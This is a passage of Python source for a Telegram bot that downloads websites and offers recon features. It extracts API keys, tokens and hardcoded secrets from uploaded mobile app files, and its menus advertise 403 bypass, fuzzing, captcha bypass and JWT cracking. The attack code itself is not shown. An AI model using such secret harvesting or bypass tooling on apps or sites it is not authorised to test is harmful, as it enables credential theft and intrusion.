    lim      = get_limit(db, u)
    dls      = u.get("downloads", [])
    total_mb = sum(d.get("size_mb", 0) for d in dls)
    success  = sum(1 for d in dls if d.get("status") == "success")
    failed   = len(dls) - success

    bar = pbar(u["count_today"], lim if lim > 0 else max(u["count_today"], 1))

    await update.effective_message.reply_text(
        "📊 *My Statistics*\n\n"
        "👤 *%s*\n"
        "🆔 `%d`\n\n"
        "📅 *Today:*\n"
        "`%s`\n"
        "Used: `%d` / `%s`\n\n"
        "📦 *All Time:*\n"
        "Downloads: `%d` total\n"
        "✅ Success: `%d`  ❌ Failed: `%d`\n"
        "💾 Data: `%.1f MB`" % (
            u["name"], uid,
            bar, u["count_today"], "∞" if lim == 0 else str(lim),
            u["total_downloads"], success, failed, total_mb,
        ),
        parse_mode="Markdown"
    )





async def handle_app_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    User က APK/IPA/ZIP/JAR upload လုပ်ရင် auto-detect ပြီး analyze လုပ်
    """
    doc = update.message.document
    if not doc:
        return

    uid   = update.effective_user.id
    uname = update.effective_user.first_name or "User"

    # ── Force join check ─────────────────────────
    if not await check_force_join(update, context):
        return

    # ── File type check ──────────────────────────
    fname    = doc.file_name or ""
    ext      = os.path.splitext(fname.lower())[1]
    fsize_mb = doc.file_size / 1024 / 1024 if doc.file_size else 0

    if ext not in _APP_EXTS:
        # Not an app file — ignore silently
        return

    # ── Size limit ───────────────────────────────
    if fsize_mb > APP_MAX_MB:
        await update.message.reply_text(
            f"⚠️ File ကြီးလွန်းတယ် (`{fsize_mb:.1f}MB`)\n"
            f"📏 Max: `{APP_MAX_MB}MB`",
            parse_mode='Markdown'
        )
        return

    # ── Rate limit ───────────────────────────────
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.message.reply_text(f"⏱️ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    file_type = _APP_EXTS.get(ext, ext.upper())
    msg = await update.message.reply_text(
        f"📱 *{file_type} Detected!*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📄 `{fname}`\n"
        f"💾 `{fsize_mb:.1f} MB`\n\n"
        f"⬇️ Downloading from Telegram...",
        parse_mode='Markdown'
    )

    # ── Download file from Telegram ──────────────
    work_dir  = os.path.join(APP_ANALYZE_DIR, str(uid))
    os.makedirs(work_dir, exist_ok=True)
    safe_name = re.sub(r'[^\w\.\-]', '_', fname)
    save_path = os.path.join(work_dir, safe_name)

    try:
        tg_file = await context.bot.get_file(doc.file_id)
        await tg_file.download_to_drive(save_path)
    except Exception as e:
        await msg.edit_text(f"❌ Download error: `{type(e).__name__}`", parse_mode='Markdown')
        return

    # ── Save path for /appassets command ─────────
    async with db_lock:
        db2 = _load_db_sync()
        u2  = get_user(db2, uid, uname)
        u2["last_uploaded_app"] = save_path
        _save_db_sync(db2)

    await msg.edit_text(
        f"📱 *{file_type} — `{fname}`*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Downloaded `{fsize_mb:.1f}MB`\n\n"
        f"🔍 Phase 1: Text/Source scanning...\n"
        f"📦 Phase 2: Binary string extraction...\n"
        f"🔑 Phase 3: Secret/key detection...\n\n"
        f"⏳ Analyzing...",
        parse_mode='Markdown'
    )

    # ── Progress tracking ─────────────────────────
    prog_q = []
    async def _prog_loop():
        while True:
            await asyncio.sleep(3)
            if prog_q:
                txt = prog_q[-1]; prog_q.clear()
                try:
                    await msg.edit_text(
                        f"📱 *Analyzing `{fname}`*\n\n{txt}",
                        parse_mode='Markdown'
                    )
                except Exception:
                    pass

    prog_task = asyncio.create_task(_prog_loop())

    try:
        result = await asyncio.to_thread(
            analyze_app_file, save_path, lambda t: prog_q.append(t)
        )
    except Exception as e:
        prog_task.cancel()
        await msg.edit_text(f"❌ Analysis error: `{type(e).__name__}`\n`{str(e)[:100]}`",
                            parse_mode='Markdown')
        try: os.remove(save_path)
        except: pass
        return
    finally:
        prog_task.cancel()

    # ── Cleanup downloaded file ───────────────────
    try:
        os.remove(save_path)
    except Exception:
        pass

    # ══ Build result report ═══════════════════════
    app_info = result.get("app_info", {})
    urls     = result.get("urls", [])
    api_paths= result.get("api_paths", [])
    ws_urls  = result.get("ws_urls", [])
    secrets  = result.get("secrets", {})
    src_files= result.get("source_files", [])
    stats    = result.get("stats", {})
    errors   = result.get("errors", [])

    # ── Platform badge ────────────────────────────
    platform = app_info.get("platform", "")
    plat_icon = "🤖" if platform == "Android" else ("🍎" if platform == "iOS" else "📦")

    lines = [
        f"📱 *App Analysis — `{fname}`*",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"{plat_icon} `{result['file_type']}` | 💾 `{result['file_size_mb']}MB`",
        f"📂 Files: `{stats.get('total_files',0)}` | Scanned: `{stats.get('text_files_scanned',0)}`",
        f"🌐 URLs: `{stats.get('unique_urls',0)}` | 🛤 API Paths: `{stats.get('api_paths',0)}`",
        f"🔌 WebSocket: `{stats.get('ws_urls',0)}` | 🔑 Secret types: `{stats.get('secret_types',0)}`",
        "",
    ]

    # App Info
    if app_info:
        lines.append(f"*{'🤖 Android' if platform == 'Android' else '🍎 iOS'} App Info:*")
        pkg = app_info.get("package") or app_info.get("bundle_id", "")
        if pkg:
            lines.append(f"  📦 `{pkg}`")
        perms = app_info.get("permissions", [])[:8]
        if perms:
            lines.append(f"  🔐 Permissions: `{', '.join(perms[:5])}`{'...' if len(perms)>5 else ''}")
        url_schemes = app_info.get("url_schemes", [])
        if url_schemes:
            lines.append(f"  🔗 URL Schemes: `{'`, `'.join(url_schemes[:4])}`")
        # Meta-data with potential API keys
        meta = app_info.get("meta_data", {})
        interesting_meta = {k: v for k, v in meta.items()
                           if any(kw in k.lower() for kw in
                                  ['api', 'key', 'secret', 'token', 'firebase',
                                   'google', 'facebook', 'stripe', 'url', 'host'])}
        if interesting_meta:
            lines.append(f"  🗝 Meta-data keys ({len(interesting_meta)}):")
            for k, v in list(interesting_meta.items())[:5]:
                lines.append(f"     • `{k}` = `{v[:40]}`")
        # iOS plist keys
        plist_keys = app_info.get("keys", {})
        if plist_keys:
            lines.append(f"  🗝 Config keys ({len(plist_keys)}):")
            for k, v in list(plist_keys.items())[:5]:
                lines.append(f"     • `{k}` = `{v[:40]}`")
        lines.append("")

    # Secrets found
    if secrets:
        lines.append(f"*🔑 Potential Secrets Found ({len(secrets)} types):*")
        for name, count in sorted(secrets.items(), key=lambda x: -x[1]):
            risk = "🔴" if name in ('AWS Key', 'AWS Secret', 'Private Key', 'Stripe Key',
                                     'Hardcoded Pass', 'JWT Token') else "🟡"
            lines.append(f"  {risk} `{name}` × {count}")
        lines.append("")

    # API paths
    if api_paths:
        lines.append(f"*🛤 API Paths ({len(api_paths)}):*")
        for p in api_paths[:15]:
            lines.append(f"  🟢 `{p}`")
        if len(api_paths) > 15:
            lines.append(f"  _...and {len(api_paths)-15} more in JSON report_")
        lines.append("")

    # Full URLs (top domains)
    if urls:
        # Group by domain
        domain_map = {}
        for u in urls:
            try:
                d = urlparse(u).netloc
                domain_map.setdefault(d, []).append(u)
            except Exception:
                pass
        lines.append(f"*🌐 Hosts Found ({len(domain_map)} unique):*")
        for domain, durls in sorted(domain_map.items(), key=lambda x: -len(x[1]))[:10]:
            lines.append(f"  🔵 `{domain}` ({len(durls)} URLs)")
        lines.append("")

    # WebSocket
    if ws_urls:
        lines.append(f"*🔌 WebSocket URLs ({len(ws_urls)}):*")
        for w in ws_urls[:5]:
            lines.append(f"  🟣 `{w[:80]}`")
        lines.append("")

    # Top source files
    if src_files:
        lines.append(f"*📄 Hot Source Files ({len(src_files)}):*")
        for sf in src_files[:8]:
            fname_short = sf["file"].split("/")[-1]
            tags = []
            if sf["urls"] > 0:   tags.append(f"{sf['urls']} URLs")
            if sf["secrets"]:    tags.append(f"🔑 {','.join(sf['secrets'][:2])}")
            lines.append(f"  📝 `{fname_short}` — {' | '.join(tags)}")
        lines.append("")

    if errors:
        lines.append(f"⚠️ _Errors: {len(errors)}_")

    lines.append("⚠️ _Passive analysis only — no exploitation_")

    report_text = "\n".join(lines)

    # ── Send text report ──────────────────────────
    try:
        if len(report_text) <= 4000:
            await msg.edit_text(report_text, parse_mode='Markdown')
        else:
            await msg.edit_text(report_text[:4000], parse_mode='Markdown')
            await update.message.reply_text(report_text[4000:8000], parse_mode='Markdown')
    except Exception:
        await update.message.reply_text(report_text[:4000], parse_mode='Markdown')

    # ── Export full JSON report ───────────────────
    try:
        safe_fname = re.sub(r'[^\w\-]', '_', os.path.splitext(fname)[0])
        ts         = datetime.now().strftime("%Y%m%d_%H%M%S")
        json_path  = os.path.join(APP_ANALYZE_DIR, f"app_{safe_fname}_{ts}.json")

        export = {
            "filename":    fname,
            "file_type":   result["file_type"],
            "file_size_mb":result["file_size_mb"],
            "analyzed_at": datetime.now().isoformat(),
            "app_info":    app_info,
            "stats":       stats,
            "api_paths":   api_paths,
            "urls":        urls,
            "ws_urls":     ws_urls,
            "secrets_found": {k: f"×{v}" for k, v in secrets.items()},
            "source_files":  src_files,
            "errors":        errors[:20],
        }
        with open(json_path, 'w', encoding='utf-8') as jf:
            json.dump(export, jf, ensure_ascii=False, indent=2)

        cap = (
            f"📦 *App Analysis Report*\n"
            f"📱 `{fname}`\n"
            f"🌐 `{stats.get('unique_urls',0)}` URLs | "
            f"🛤 `{stats.get('api_paths',0)}` API paths | "
            f"🔑 `{stats.get('secret_types',0)}` secret types"
        )
        with open(json_path, 'rb') as jf:
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=jf,
                filename=f"app_{safe_fname}_{ts}.json",
                caption=cap,
                parse_mode='Markdown'
            )
        os.remove(json_path)

    except Exception as e:
        logger.warning("App JSON export error: %s", e)



async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.first_name or "User"
    async with db_lock:
        db2 = _load_db_sync()
        get_user(db2, uid, uname)
        _save_db_sync(db2)

    js_status   = "✅ JS Ready" if PUPPETEER_OK else "⚠️ JS Off"
    adm_line     = "\n\n🔧 *Admin Panel:* /admin" if uid in ADMIN_IDS else ""

    await update.effective_message.reply_text(
        f"👋 *မင်္ဂလာပါ, {uname}!*\n"
        f"🌐 *Website Downloader Bot v17.0*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📥 *Download Commands:*\n"
        f"  `/download <url>` — Single page\n"
        f"  `/fullsite <url>` — Full website\n"
        f"  `/jsdownload <url>` — JS/React site _{js_status}_\n"
        f"  `/resume <url>` — Download ဆက်လုပ်ရန်\n"
        f"  `/cancel` — Download ရပ်ရန်\n\n"
        f"🔍 *Tools:*\n"
        f"  `/vuln <url>` — Security scan\n"
        f"  `/api <url>` — API discovery\n"
        f"  `/tech <url>` — Tech stack fingerprint\n"
        f"  `/extract <url>` — Secret/key scanner\n"
        f"  `/subdomains <domain>` — Subdomain enumeration\n"
        f"  `/bypass403 <url>` — 403 bypass tester\n"
        f"  `/fuzz <url>` — Path & param fuzzer\n"
        f"  `/monitor` — Change alert monitor\n"
        f"  `/smartfuzz <url>` — 🗂️ Context-aware smart fuzzer\n"
        f"  `/antibot <url>` — 🤖 Anti-bot / Captcha bypass\n"
        f"  `/jwtattack <token>` — 🎟️ JWT decode & crack\n\n"
        f"📱 *App Analyzer:*\n"
        f"  APK / IPA / ZIP / JAR upload လုပ်ပါ\n"
        f"  → Auto API + Secret extraction\n\n"
        f"📊 *Account:*\n"
        f"  `/status` — Usage ကြည့်ရန်\n"
        f"  `/history` — Download history\n"
        f"  `/mystats` — Detailed stats\n\n"
        f"🔒 SSRF Protected{adm_line}\n\n"
        f"❓ /help — Commands အကူအညီ",
        parse_mode='Markdown'
    )



async def cmd_ai(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/ai <question> — Gemini AI ကို တိုက်ရိုက် မေးနိုင်တယ်"""
    uid = update.effective_user.id

    allowed, wait_sec = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(
            f"⏱️ `{wait_sec}` seconds စောင့်ပါ", parse_mode='Markdown')
        return

    if not context.args:
        await update.effective_message.reply_text(
            "🤖 *Gemini AI Assistant*\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "*Usage:*\n"
            "  `/ai <မေးချင်တာ>`\n\n"
            "*Examples:*\n"
            "  `/ai SQL injection ဆိုတာဘာလဲ`\n"
            "  `/ai wordpress common vulnerabilities`\n"
            "  `/ai JWT token bypass techniques`\n"
            "  `/ai python async ဘယ်လိုသုံးလဲ`\n\n"
            "💡 _Security, coding, recon မေးခွန်းတွေ မေးနိုင်တယ်_",
            parse_mode='Markdown'
        )
        return

    question = " ".join(context.args).strip()
    if len(question) > 2000:
        await update.effective_message.reply_text("⚠️ မေးခွန်း ၂၀၀၀ character အောက်ထားပါ")
        return

    msg = await update.effective_message.reply_text(
        "🤖 *Gemini AI မေးနေပါတယ်...*", parse_mode='Markdown'
    )

    try:
        answer = await gemini_ask(question)
    except Exception as e:
        await msg.edit_text(f"❌ AI Error: `{type(e).__name__}`", parse_mode='Markdown')
        return

    if not answer:
        await msg.edit_text("❌ AI မှ response မရပါ — ခဏနေပြီး ထပ်ကြိုးစားပါ")
        return

    header = f"🤖 *AI:* _{question[:60]}{'...' if len(question)>60 else ''}_\n━━━━━━━━━━━━━━━━━━━━\n\n"
    full   = header + answer

    try:
        if len(full) <= 4000:
            await msg.edit_text(full, parse_mode='Markdown')
        else:
            await msg.edit_text(full[:4000], parse_mode='Markdown')
            remaining = full[4000:]
            while remaining:
                await update.effective_message.reply_text(remaining[:4000], parse_mode='Markdown')
                remaining = remaining[4000:]
    except BadRequest:
        try:
            await msg.edit_text(f"🤖 AI:\n\n{answer[:4000]}")
        except Exception:
            await update.effective_message.reply_text(f"🤖 AI:\n\n{answer[:4000]}")


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid     = update.effective_user.id
    is_adm  = uid in ADMIN_IDS
    js_st    = "✅ Ready" if PUPPETEER_OK else "❌ `npm install puppeteer`"
    base = (
        "📖 *Commands Guide — v17.0*\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"

        "📥 *Website Download*\n"
        "  `/download <url>`\n"
        "   └ Single page HTML + assets\n\n"
        "  `/fullsite <url>`\n"
        "   └ Website အပြည့် (sitemap scan ပါ)\n\n"
        "  `/jsdownload <url>`\n"
        "   └ React/Vue/Angular JS sites\n"
        "   └ Status: " + js_st + "\n\n"
        "  `/jsfullsite <url>`\n"
        "   └ JS + Full crawl ပေါင်းစပ်\n\n"
        "  `/resume <url>`\n"
        "   └ ကျသွားလျှင် ဆက်လုပ်ရန်\n\n"

        "📱 *App Analyzer (Upload File):*\n"
        "  APK / IPA / ZIP / JAR / AAB / JAR\n"
        "   └ Chat ထဲ file drop ရုံသာ\n"
        "   └ API endpoints + Secrets + Hosts\n"
        "   └ AndroidManifest / Info.plist parse\n"
        "   └ JSON report auto-export\n"
        f"   └ Max size: `{APP_MAX_MB}MB`\n\n"
        "🔍 *Scan & Discovery*\n"
        "  `/vuln <url>` — Security vulnerability scan\n"
        "  `/api <url>` — API endpoint discovery\n"
        "  `/tech <url>` — Tech stack fingerprinter\n"
        "  `/extract <url>` — Secret/API key scanner (JS bundles)\n\n"
        "🔓 *Advanced Recon*\n"
        "  `/subdomains <domain>` — Subdomain enum (crt.sh + brute-force)\n"
        "  `/bypass403 <url>` — 403 bypass (50+ techniques)\n"
        "  `/fuzz <url> [paths|params]` — HTTP path & param fuzzer\n\n"
        "🔔 *Monitoring*\n"
        "  `/monitor add <url> [min] [label]` — Alert on page change\n"
        "  `/monitor list|del|clear` — Manage monitors\n\n"

        "📊 *My Account*\n"
        "  `/status` — Daily limit + usage\n"
        "  `/history` — Download log (last 10)\n"
        "  `/mystats` — Total stats\n\n"

        "💡 *Tips:*\n"
        "  • 50MB+ ဆိုရင် auto split လုပ်ပြီး ပို့ပေးမယ်\n"
        "  • JS site error ဖြစ်ရင် `/jsdownload` သုံးပါ\n"
        "  • Download ကျရင် `/resume` နဲ့ ဆက်နိုင်တယ်\n"
        "  • 🔒 SSRF + Path traversal protected\n\n"

        "🤖 *AI Assistant (Gemini)*\n"
        "  `/ai <question>` — Security, coding မေးခွန်းများ\n"
        "   └ AI ကို တိုက်ရိုက် မေးနိုင်တယ်\n"
        "   └ `/vuln` + `/fullsite` မှာ AI auto-assist ပါ"
    )

    admin_section = (
        "\n\n👑 *Admin Commands:*\n"
        "  `/admin` — Admin panel\n"
        "  `/ban` `/unban` `/setlimit` `/userinfo`\n"
        "  `/broadcast` `/allusers` `/setpages` `/setassets`\n\n"
            )

    await update.effective_message.reply_text(
        base + (admin_section if is_adm else ""),
        parse_mode='Markdown'
    )

async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, update.effective_user.id, update.effective_user.first_name)
        reset_daily(u)
        _save_db_sync(db)
    lim  = get_limit(db, u)
    used = u["count_today"]
    bar  = pbar(used, lim if lim > 0 else max(used, 1))
    await update.effective_message.reply_text(
        f"📊 *Status*\n\n👤 {u['name']}\n"
        f"🚫 Banned: {'Yes ❌' if u['banned'] else 'No ✅'}\n\n"
        f"📅 Today:\n`{bar}`\n"
        f"Used: `{used}` / `{'∞' if lim==0 else lim}`\n"
        f"📦 Total: `{u['total_downloads']}`",
        parse_mode='Markdown'
    )

async def cmd_history(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, update.effective_user.id)
    dls = u.get("downloads",[])[-10:]
    if not dls:
        await update.effective_message.reply_text("📭 History မရှိသေးပါ"); return
    lines = ["📜 *Download History*\n"]
    for d in reversed(dls):
        icon = {"success":"✅","too_large":"⚠️"}.get(d["status"],"❌")
        lines.append(f"{icon} `{d['url'][:45]}`\n   {d['time']} | {d['size_mb']}MB")
    await update.effective_message.reply_text("\n".join(lines), parse_mode='Markdown')


# ── Core download runner ──────────────────────────

async def _run_download(
    update: Update, context: ContextTypes.DEFAULT_TYPE,
    url: str, full_site: bool, use_js: bool,
    resume_mode: bool = False
):
    uid   = update.effective_user.id
    uname = update.effective_user.first_name

    # ── Rate limit check ──────────────────────────
    if not resume_mode:
        allowed, wait_sec = check_rate_limit(uid)
        if not allowed:
            await update.effective_message.reply_text(
                f"⏱️ နည်းနည်းစောင့်ပါ — `{wait_sec}` seconds ကျန်သေးတယ်",
                parse_mode='Markdown'
            )
            return

    # ── SSRF pre-check ────────────────────────────
    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(
            f"🚫 URL ကို download လုပ်ခွင့်မပြုပါ\n`{reason}`",
            parse_mode='Markdown'
        )
        return

    # ── DB checks (with lock) ─────────────────────
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, uid, uname)
        reset_daily(u)

        if u["banned"]:
            _save_db_sync(db)
            await update.effective_message.reply_text("🚫 Ban ထားပါတယ်"); return
        if not db["settings"]["bot_enabled"] and uid not in ADMIN_IDS:
            _save_db_sync(db)
            await update.effective_message.reply_text("🔴 Bot ယာယီပိတ်ထားပါတယ်"); return
        if not resume_mode and not can_download(db, u):
            lim = get_limit(db, u)
            _save_db_sync(db)
            await update.effective_message.reply_text(f"⛔ Daily limit ({lim}) ပြည့်ပါပြီ"); return
        _save_db_sync(db)

    mode_txt = ("🌐 Full" if full_site else "📄 Single") + (" ⚡JS" if use_js else "")
    msg = await update.effective_message.reply_text(
        f"⏳ *Download စနေပါတယ်{'(Resume)' if resume_mode else ''}...*\n"
        f"🔗 `{sanitize_log_url(url)}`\n📋 {mode_txt}\n\n"
        f"`{'░'*18}`  0%",
        parse_mode='Markdown'
    )

    last = {'t': ''}
    def sync_cb(text): last['t'] = text

    # ── Cancel flag — /cancel command ───────────────
    cancel_event = asyncio.Event()
    _cancel_flags[uid] = cancel_event

    async def progress_loop():
        while True:
            await asyncio.sleep(2.5)
            if cancel_event.is_set():
                return
            if last['t']:
                try:
                    await msg.edit_text(
                        f"⏳ *Download နေဆဲ...*\n🔗 `{sanitize_log_url(url)}`\n\n{last['t']}",
                        parse_mode='Markdown'
                    )
                except RetryAfter as e:
                    await asyncio.sleep(e.retry_after + 1)
                except BadRequest:
                    pass

    prog = asyncio.create_task(progress_loop())

    async with download_semaphore:
        # Check cancel before starting heavy work
        if cancel_event.is_set():
            prog.cancel()
            _cancel_flags.pop(uid, None)
            await msg.edit_text("🛑 Download cancelled")
            return
        try:
            async with db_lock:
                db2 = _load_db_sync()
            mp = db2["settings"]["max_pages"]
            ma = db2["settings"]["max_assets"]

            # ── AI: hidden paths ရှာပြီး seed URLs ထပ်ထည့် ──
            ai_paths2 = []
            if GEMINI_AVAILABLE and full_site:
                try:
                    await msg.edit_text(
                        f"🤖 *AI: hidden paths ရှာနေပါတယ်...*\n🔗 `{sanitize_log_url(url)}`",
                        parse_mode='Markdown', reply_markup=cancel_kb
                    )
                    ai_paths2 = await _ai_get_hidden_paths(url)
                except Exception as e:
                    logger.warning("AI hidden paths error: %s", e)

            files, error, stats, size_mb = await asyncio.to_thread(
                download_website, url, full_site, use_js, mp, ma, sync_cb, resume_mode,
                None, ai_paths2   # cancel_check=None (older ver), ai_seed_paths
            )
        except Exception as e:
            prog.cancel()
            err_name = type(e).__name__
            err_hint = {
                "ConnectionError":  "🌐 ဆာဗာနဲ့ ချိတ်ဆက်မရပါ",
                "TimeoutError":     "⏱️ Response timeout ဖြစ်သွားတယ်",
                "SSLError":         "🔒 SSL certificate ပြဿနာ",
                "TooManyRedirects": "🔄 Redirect loop ဖြစ်နေတယ်",
            }.get(err_name, f"⚠️ {err_name}")
            await msg.edit_text(
                f"❌ *Download မအောင်မြင်ဘူး*\n\n"
                f"{err_hint}\n\n"
                f"▸ ဆက်လုပ်ဖို့: `/resume {url}`\n"
                f"▸ JS site ဆိုရင်: `/jsdownload {url}`",
                parse_mode='Markdown'
            )
            async with db_lock:
                db3 = _load_db_sync()
                u3  = get_user(db3, uid)
                log_download(u3, url, 0, "error")
                _save_db_sync(db3)
            _cancel_flags.pop(uid, None)
            return

    prog.cancel()
    _cancel_flags.pop(uid, None)   # download finished — remove flag

    # Check if cancelled during download
    if cancel_event.is_set():
        await msg.edit_text("🛑 Download ကို cancel လုပ်ပြီးပါပြီ")
        return

    if error:
        await msg.edit_text(f"❌ {error}"); return

    is_split = len(files) > 1
    await msg.edit_text(
        f"📤 Upload နေပါတယ်...\n💾 {size_mb:.1f} MB"
        + (f" → {len(files)} parts" if is_split else ""),
        parse_mode='Markdown'
    )

    try:
        for i, fpath in enumerate(files):
            part_label = f" (Part {i+1}/{len(files)})" if is_split else ""
            cap = (
                f"{'✅' if i==len(files)-1 else '📦'} *Done{part_label}*\n"
                f"🔗 `{sanitize_log_url(url)}`\n"
                f"📄 {stats['pages']}p | 📦 {stats['assets']}a | 💾 {size_mb:.1f}MB"
            )
            # ── RetryAfter-aware upload (3 attempts) ──────
            for attempt in range(3):
                try:
                    with open(fpath, 'rb') as f:
                        await context.bot.send_document(
                            chat_id=update.effective_chat.id,
                            document=f, filename=os.path.basename(fpath),
                            caption=cap, parse_mode='Markdown'
                        )
                    break  # success
                except RetryAfter as e:
                    wait = e.retry_after + 2
                    logger.warning("Upload RetryAfter: waiting %ds", wait)
                    await asyncio.sleep(wait)
                except Exception:
                    if attempt == 2:
                        raise
                    await asyncio.sleep(3)

            os.remove(fpath)
            await asyncio.sleep(1)

        join_hint = (
            "\n\n*Combine လုပ်နည်း:*\n```\ncat *.part*.zip > full.zip\n```"
        ) if is_split else ""

        await msg.edit_text(f"✅ ပြီးပါပြီ 🎉{join_hint}", parse_mode='Markdown')

        async with db_lock:
            db4 = _load_db_sync()
            u4  = get_user(db4, uid)
            log_download(u4, url, size_mb, "success")
            _save_db_sync(db4)

    except RetryAfter as e:
        await msg.edit_text(f"❌ Telegram flood limit — `{e.retry_after}s` နောက်မှ ထပ်ကြိုးစားပါ")
    except Exception as e:
        await msg.edit_text(f"❌ Upload error: {type(e).__name__}")


# ── Command wrappers ──────────────────────────────

async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/cancel — Download ချက်ချင်း ရပ်ဆိုင်းမည်"""
    uid = update.effective_user.id
    event = _cancel_flags.get(uid)
    if event and not event.is_set():
        event.set()
        await update.effective_message.reply_text(
            "🛑 *Download ချက်ချင်း ရပ်ဆိုင်းနေပါတယ်...*",
            parse_mode='Markdown'
        )
    else:
        await update.effective_message.reply_text(
            "ℹ️ Cancel လုပ်စရာ Download မရှိပါ\n"
            "`/download`, `/fullsite` စသည်ဖြင့် download ကနဦးစပါ",
            parse_mode='Markdown'
        )


async def cmd_download(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/download <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, False, False)

async def cmd_fullsite(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/fullsite <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, True, False)

async def cmd_jsdownload(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/jsdownload <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, False, True)

async def cmd_jsfullsite(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/jsfullsite <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, True, True)

async def cmd_resume(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/resume <url>`", parse_mode='Markdown')
    url   = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    state = load_resume(url)
    if not state["visited"] and not state["downloaded"]:
        await u.message.reply_text("⚠️ Resume state မတွေ့ပါ — `/download` ကနေ အသစ်ကနေ စပါ", parse_mode='Markdown')
        return
    await u.message.reply_text(
        f"♻️ Resume: `{len(state['visited'])}` pages, `{len(state['downloaded'])}` assets done",
        parse_mode='Markdown'
    )
    await enqueue_download(u, c, url, True, False, resume_mode=True)


# ══════════════════════════════════════════════════
# 👑  ADMIN COMMANDS
# ══════════════════════════════════════════════════

async def _send_admin_panel(target, db: dict):
    bot_on    = db["settings"]["bot_enabled"]
    today     = str(date.today())
    tu        = len(db["users"])
    tdl       = sum(u.get("total_downloads",0) for u in db["users"].values())
    banned_n  = sum(1 for u in db["users"].values() if u.get("banned"))
    today_dl  = sum(u["count_today"] for u in db["users"].values() if u.get("last_date")==today)
    kb = [
        [
            InlineKeyboardButton("👥 Users",   callback_data="adm_users"),
            InlineKeyboardButton("📊 Stats",   callback_data="adm_stats"),
        ],
        [
            InlineKeyboardButton("⚙️ Settings", callback_data="adm_settings"),
            InlineKeyboardButton(
                "🔴 Bot OFF" if bot_on else "🟢 Bot ON",
                callback_data="adm_toggle_bot"
            ),
        ],
        [InlineKeyboardButton("📜 Downloads Log", callback_data="adm_log")]
    ]
    text = (
        f"👑 *Admin Panel v17.0*\n\n"
        f"👥 Users: `{tu}` | 🚫 Banned: `{banned_n}`\n"
        f"📦 Total: `{tdl}` | Today: `{today_dl}`\n"
        f"Bot: {'🟢 ON' if bot_on else '🔴 OFF'}\n"
        f"⚡ Concurrent: `{MAX_WORKERS}` | Limit: `{db['settings']['global_daily_limit']}`\n"
        f"🔒 SSRF/Traversal/RateLimit: ✅\n"
        f"JS: {'✅' if PUPPETEER_OK else '❌'}"
    )
    markup = InlineKeyboardMarkup(kb)
    try:
        if hasattr(target, 'edit_message_text'):
            await target.edit_message_text(text, reply_markup=markup, parse_mode='Markdown')
        else:
            await target.reply_text(text, reply_markup=markup, parse_mode='Markdown')
    except BadRequest: pass

@admin_only
async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
    await _send_admin_panel(update.message, db)

@admin_only
async def cmd_ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/ban <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
        if target in db["users"]:
            db["users"][target]["banned"] = True
            _save_db_sync(db)
            await update.effective_message.reply_text(f"🚫 `{target}` banned", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/unban <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
        if target in db["users"]:
            db["users"][target]["banned"] = False
            _save_db_sync(db)
            await update.effective_message.reply_text(f"✅ `{target}` unbanned", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_setlimit(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        return await update.effective_message.reply_text(
            "Usage:\n`/setlimit global 5`\n`/setlimit <id> 3`\n`/setlimit <id> 0` = unlimited",
            parse_mode='Markdown'
        )
    target, num_str = context.args[0], context.args[1]
    try: num = int(num_str)
    except: return await update.effective_message.reply_text("❌ Number ထည့်ပါ")
    async with db_lock:
        db = _load_db_sync()
        if target == "global":
            db["settings"]["global_daily_limit"] = num
            _save_db_sync(db)
